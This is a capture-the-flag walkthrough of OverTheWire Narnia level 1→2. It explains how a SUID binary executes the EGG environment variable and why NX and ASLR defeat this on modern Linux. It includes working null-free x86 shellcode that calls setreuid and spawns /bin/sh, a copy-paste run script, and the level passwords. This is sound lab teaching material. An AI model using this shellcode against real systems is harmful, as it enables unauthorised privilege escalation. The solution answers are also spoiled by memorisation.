---
title: "OverTheWire Narnia — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Narnia Level 1 → 2."
pubDate: "2024-06-02"
slug: "overTheWire-Narnia-Level-1-to-2"
category: "Pwn"
series: "narnia"
seriesOrder: 2
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "shellcode", "suid", "xor", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia2.html"
comments: true
readingTime: 6
---

## Login

Log in as **narnia1** using the password you obtained from Level 0 → 1 (classic run):

```bash
ssh narnia1@narnia.labs.overthewire.org -p 2226
# password: efeidiedae
```

> **Why?** Each Narnia level is a separate UNIX user. To solve 1 → 2, you must be `narnia1`.

---

## Task

Target binary: **`/narnia/narnia1`** (+ source `narnia1.c`).

If the environment variable **`EGG`** is missing, the program quits. If it’s present, the program **treats the bytes in `EGG` as a function and jumps to them**. Your job: put **shellcode** in `EGG` so the binary executes it and drops you into a shell running as **narnia2**.

---

## A little bit of Theory

* `ret = getenv("EGG"); ret();` casts a `char *` environment pointer into a function pointer `int (*ret)()` and executes an indirect `call` (e.g. `call eax`) directly to that address. At the CPU level, x86 makes no distinction between data strings and machine code — instruction fetch simply reads bytes from `EIP` as long as the page mapping has execute permission (`PROT_EXEC`).
* **Why NX / DEP matters**: On modern Linux binaries, the stack and initial environment block (`envp`) are marked read/write only (`RW`, non-executable) via the `PT_GNU_STACK` ELF header and the CPU's NX/XD page-table bit. Jumping to `EGG` on an NX-enabled binary triggers an immediate `SIGSEGV`. `narnia1` is intentionally built with an executable stack (`RWE`) so you can practice writing raw machine code.
* **Environment strings and the NUL-byte constraint**: Process environment entries live on the stack as contiguous NUL-terminated `"KEY=VALUE\0"` C-strings. Any `0x00` byte inside `EGG` prematurely terminates the string during `export` or `getenv()`, and shell command substitution `$(...)` strips or rejects NUL bytes anyway. That is why every instruction in the payload uses **null-free encodings**:
  * `xor eax, eax` (`\x31\xc0`) zeroes `eax` in 2 bytes without an immediate `0`.
  * `mov al, 0x31` (`\xb0\x31`) sets the syscall number in the low 8-bit register instead of `mov eax, 0x31` (which would embed three `\x00` bytes).
  * Pushing `//bin/sh` (`\x68\x2f\x2f\x73\x68` + `\x68\x2f\x62\x69\x6e`) makes the path exactly 8 bytes so no NUL padding is needed; the Linux VFS collapses duplicate slashes (`//bin/sh` == `/bin/sh`).
* **SUID privilege retention (`geteuid` + `setreuid` + `execve`)**: Even though `narnia1` runs with `EUID = narnia2`, its `RUID` is still `narnia1`. Standard `/bin/sh` (`dash`) detects `RUID != EUID` at startup and drops `EUID` back down to `RUID` unless the caller explicitly aligns them first. Our 32-bit x86 `int 0x80` shellcode therefore runs three syscalls in sequence:

```text
  EGG in envp (stack)
  +-------------------------------------------------------------------+
  | 1. xor eax/ebx/ecx/edx; mov al, 0x31; int 0x80  --> geteuid()     |
  |    returns EUID (narnia2) in EAX                                  |
  | 2. xchg ebx, eax; mov ecx, ebx; mov al, 0x46; int 0x80            |
  |    --> setreuid(euid, euid) sets RUID = EUID = narnia2            |
  | 3. push 0; push "//bin/sh"; execve("/bin/sh", ["/bin/sh", 0], 0)  |
  |    --> al = 0x0b, int 0x80 replaces image with narnia2 shell      |
  +-------------------------------------------------------------------+
```

**Further reading:**

* <a href="https://man7.org/linux/man-pages/man7/environ.7.html" target="_blank" rel="noopener">`environ(7)` — environment variables</a>
* <a href="https://man7.org/linux/man-pages/man2/setreuid.2.html" target="_blank" rel="noopener">`setreuid(2)`</a>
* <a href="https://syscalls.kernelgrok.com/" target="_blank" rel="noopener">Linux i386 syscall reference</a>

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>

int main(){
    int (*ret)();

    if(getenv("EGG")==NULL){
        printf("Give me something to execute at the env-variable EGG\n");
        exit(1);
    }

    printf("Trying to execute EGG!\n");
    ret = getenv("EGG");
    ret();
    return 0;
}
```

> **Why?** You can see it grabs `EGG` and calls it as a function. So we just need valid, null-free shellcode in `EGG`.

---

## Solution

1. **Baseline run (without `EGG`)**

   ```bash
   cd /narnia
   ./narnia1
   # Give me something to execute at the env-variable EGG
   ```

   *Why?* Confirms `EGG` is mandatory.

2. **Export `EGG` with null-free shellcode (preserve SUID, then execve)**

   The payload below:

   * gets EUID → copies to both RUID & EUID via `setreuid` (so the shell **keeps** SUID),
   * executes `/bin/sh` without null bytes in the middle.

```bash
unset EGG
export EGG=$(python3 - <<'PY'
import sys
sys.stdout.buffer.write(
    b"\x31\xc0\x31\xdb\x31\xc9\x31\xd2"
    b"\xb0\x31\xcd\x80\x93\x89\xd9\xb0\x46\xcd\x80"
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
    b"\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"
)
PY
)
```

*Why?* No `\x00` bytes inside; privilege sync happens before spawning the shell.

3. **Run the program and grab the password**

```bash
./narnia1
Trying to execute EGG!
whoami
# narnia2
cat /etc/narnia_pass/narnia2
```

---

## Password

> From my (classic) run, the next password is:

```
nairiepecu
```

*(If your environment differs, copy whatever your terminal prints.)*

---

## Inspecting ELF protections & tracing syscalls

Before running arbitrary bytes in `EGG`, you can verify the binary's memory permissions and test your shellcode behavior safely:

* **Verify executable stack with `readelf`**: Run `readelf -l /narnia/narnia1` and inspect the `GNU_STACK` program header. Seeing `RWE` (Read, Write, Execute) instead of `RW` confirms why bytes in `envp` on the stack can execute; `objdump -d -M intel /narnia/narnia1` shows `getenv@plt` followed by an indirect `call` in `main`.
* **Trace syscalls with `strace`**: If your shellcode crashes, `strace ./narnia1` prints each `int 0x80` syscall (`geteuid32`, `setreuid32`, `execve`) and its return value. Remember that `ptrace` disables SUID elevation (`AT_SECURE`), so `geteuid` reports `narnia1` under `strace` — verify the sequence works there, then run `./narnia1` directly to escalate.

---

## Troubleshooting

* **Segmentation fault** → Your `EGG` likely contains a `\x00` and got truncated, or a byte was mangled by shell quoting. Generate bytes with `sys.stdout.buffer.write(b"...")`, not `print("...")`, and keep `export EGG=$(...)` double-quoted or clean of trailing newlines/word-splitting surprises (`0x20`/`0x09` if unquoted).
* **Shell drops privileges** (`whoami` shows `narnia1`) → Ensure you used the `geteuid/setreuid` sequence and that the binary is SUID narnia2:

  ```bash
  ls -l /narnia/narnia1   # should show: -r-sr-x---
  cat /proc/self/status | sed -n 's/^Uid:/Uid:/p'   # Euid should be narnia2
  ```
* **Program still prints “Give me something to execute…”** → You’re in a new shell without the var. Re-export `EGG` in the same session before running `./narnia1`.

---

## Why this bug class disappears on modern Linux

Several layers of compiler, kernel, and hardware protection block `getenv` -> function-pointer execution on modern systems:

* **Strict C type checking**: Assigning `char *` (`getenv`) to `int (*)()` (`ret`) violates C type rules; modern compilers (`GCC 14+`, `Clang`) reject `-Wincompatible-pointer-types` as a compile error.
* **Hardware `W^X` / NX enforcement**: Default builds emit `PT_GNU_STACK` with `RW` (never `E`), causing an immediate `SIGSEGV` if control flow jumps into stack, heap, or `envp` memory.
* **ASLR, PIE, and `AT_SECURE`**: ASLR and PIE randomize stack and code mappings, while `ld.so` scrubs dangerous loader variables (`LD_PRELOAD`, `LD_LIBRARY_PATH`) under `AT_SECURE` for SUID binaries — though any SUID program must still treat custom variables like `EGG` as untrusted input.

---

## Copy-paste quick run (one shot)

```bash
ssh narnia1@narnia.labs.overthewire.org -p 2226
# password: efeidiedae

unset EGG
export EGG=$(python3 - <<'PY'
import sys
sys.stdout.buffer.write(
    b"\x31\xc0\x31\xdb\x31\xc9\x31\xd2"
    b"\xb0\x31\xcd\x80"
    b"\x93\x89\xd9"
    b"\xb0\x46\xcd\x80"
    b"\x31\xc0\x50"
    b"\x68\x2f\x2f\x73\x68"
    b"\x68\x2f\x62\x69\x6e"
    b"\x89\xe3\x50\x53\x89\xe1"
    b"\x99\xb0\x0b\xcd\x80")
PY
)

cd /narnia
./narnia1
whoami
cat /etc/narnia_pass/narnia2
```

---

**Congrats 🎉** You used an **environment-variable shellcode** to escalate from **narnia1 → narnia2** while safely preserving SUID. On to **Level 2 → 3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
